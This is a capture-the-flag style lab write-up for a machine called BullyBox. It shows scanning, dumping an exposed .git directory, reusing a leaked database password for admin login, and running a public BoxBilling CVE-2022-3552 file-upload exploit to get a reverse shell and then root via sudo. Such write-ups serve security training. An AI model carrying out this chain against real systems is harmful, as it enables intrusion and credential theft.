## Initial Foothold

Port scan `192.168.234.27`
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 b9:bc:8f:01:3f:85:5d:f9:5c:d9:fb:b6:15:a0:1e:74 (ECDSA)
|_  256 53:d9:7f:3d:22:8a:fd:57:98:fe:6b:1a:4c:ac:79:67 (ED25519)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.52 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
-  80 (Web) - add bullybox.local to /etc/hosts/
.git is exposed when running gobuster
```
┌──(kali㉿kali)-[~/Desktop]  
└─$ gobuster dir -u http://bullybox.local/ -w /usr/share/dirb/wordlists/common.txt
.git/HEAD            (Status: 200) [Size: 23]
.hta                 (Status: 403) [Size: 279]
.htaccess            (Status: 403) [Size: 279]
.htpasswd            (Status: 403) [Size: 279]
```

We found bb-admin page when enumerating with a medium list.
```
┌──(kali㉿kali)-[~/Desktop]  
└─$ gobuster dir -u http://bullybox.local/ -w /usr/share/dirb/wordlists/raft-medium-directories.txt
http://bullybox.local/bb-admin/staff/login
```
 
Accessing the site tells us the version of BoxBilling which is 4.22.1.5. On exploitsdb, we have 
BoxBilling <= 4.22.1.5 - 'save_file' Authenticated Arbitrary File Upload / Remote Code Execution (RCE).
We git dump.
```
┌──(kali㉿kali)-[~/offsec/bullybox]
└─$ git-dumper http://bullybox.local/.git ./crystal-git 
```
Under bb-config.php, we find some creds.
```
┌──(kali㉿kali)-[~/offsec/bullybox/crystal-git]
└─$ cat bb-config.php 
<?php
return array (
  'debug' => false,
  'salt' => 'b94ff361990c5a8a37486ffe13fabc96',
  'url' => 'http://bullybox.local/',
  'admin_area_prefix' => '/bb-admin',
  'sef_urls' => true,
  'timezone' => 'UTC',
  'locale' => 'en_US',
  'locale_date_format' => '%A, %d %B %G',
  'locale_time_format' => ' %T',
  'path_data' => '/var/www/bullybox/bb-data',
  'path_logs' => '/var/www/bullybox/bb-data/log/application.log',
  'log_to_db' => true,
  'db' =>
  array (
    'type' => 'mysql',
    'host' => 'localhost',
    'name' => 'boxbilling',
    'user' => 'admin',
    'password' => 'Playing-Unstylish7-Provided',
  ),
  'twig' =>
  array (
    'debug' => true,
    'auto_reload' => true,
    'cache' => '/var/www/bullybox/bb-data/cache',
  ),
  'api' =>
  array (
    'require_referrer_header' => false,
    'allowed_ips' =>
    array (
    ),
    'rate_span' => 3600,
    'rate_limit' => 1000,
  ),
);                          
```

We can try `admin@bullybox.local:Playing-Unstylish7-Provided`
on http://bullybox.local/bb-admin/staff/login

We login successfully. The exploit says "With at least 1 order of product".
So we create a fake account email and bought 1 order of the One Piece package.

Going back, we clone a github repo of this CVE https://github.com/0xk4b1r/CVE-2022-3552.
```
┌──(kali㉿kali)-[~/offsec/bullybox]
└─$ git clone https://github.com/0xk4b1r/CVE-2022-3552                            
Cloning into 'CVE-2022-3552'...
remote: Enumerating objects: 19, done.
remote: Counting objects: 100% (19/19), done.
remote: Compressing objects: 100% (15/15), done.
remote: Total 19 (delta 5), reused 16 (delta 4), pack-reused 0 (from 0)
Receiving objects: 100% (19/19), 5.63 KiB | 5.63 MiB/s, done.
Resolving deltas: 100% (5/5), done.
```

We edit the php shell in the python file to port 4444 and our ip address. Next we run the python file as below and obtain a reverse shell.
```
┌──(kali㉿kali)-[~/offsec/bullybox/CVE-2022-3552]
└─$ python3 CVE-2022-3552.py -d http://bullybox.local -u 'admin@bullybox.local' -p 'Playing-Unstylish7-Provided' 
[+] Successfully logged in
[+] Payload saved successfully
[+] Getting Shell
```

## Privesc
- `sudo -l` - all
- Check SUID - nothing
- Check capabilities - nothing
- id - sudo

```
sudo -i 
```